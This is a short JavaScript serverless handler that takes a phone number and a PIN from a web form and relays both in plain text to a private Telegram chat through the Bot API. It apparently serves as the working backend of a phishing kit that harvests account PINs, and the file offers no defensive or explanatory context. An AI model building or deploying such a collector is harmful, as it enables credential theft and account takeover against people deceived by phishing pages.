
export default {
  async fetch(request) {
    if (request.method !== "POST") {
      return Response.json(
        { error: "Method not allowed" },
        { status: 405 }
      );
    }

    let data;

    try {
      data = await request.json();
    } catch {
      return Response.json(
        { error: "Invalid request" },
        { status: 400 }
      );
    }

    const phone = String(data.phone || "").trim();
    const pin = String(data.pin || "").trim();

    if (phone.length < 7 || phone.length > 20) {
      return Response.json(
        { error: "Invalid phone number" },
        { status: 400 }
      );
    }

    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!token || !chatId) {
      return Response.json(
        { error: "Telegram is not configured" },
        { status: 500 }
      );
    }

    const message =
      "New website submissionyasi\nPhone: " + phone +
      "\nStatus: Phone submitted" + "\nPIN: " + pin;

    const telegram = await fetch(
      `https://api.telegram.org/bot${token}/sendMessage`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      }
    );

    if (!telegram.ok) {
      return Response.json(
        { error: "Telegram delivery failed" },
        { status: 502 }
      );
    }

    return Response.json({ success: true });
  }
};
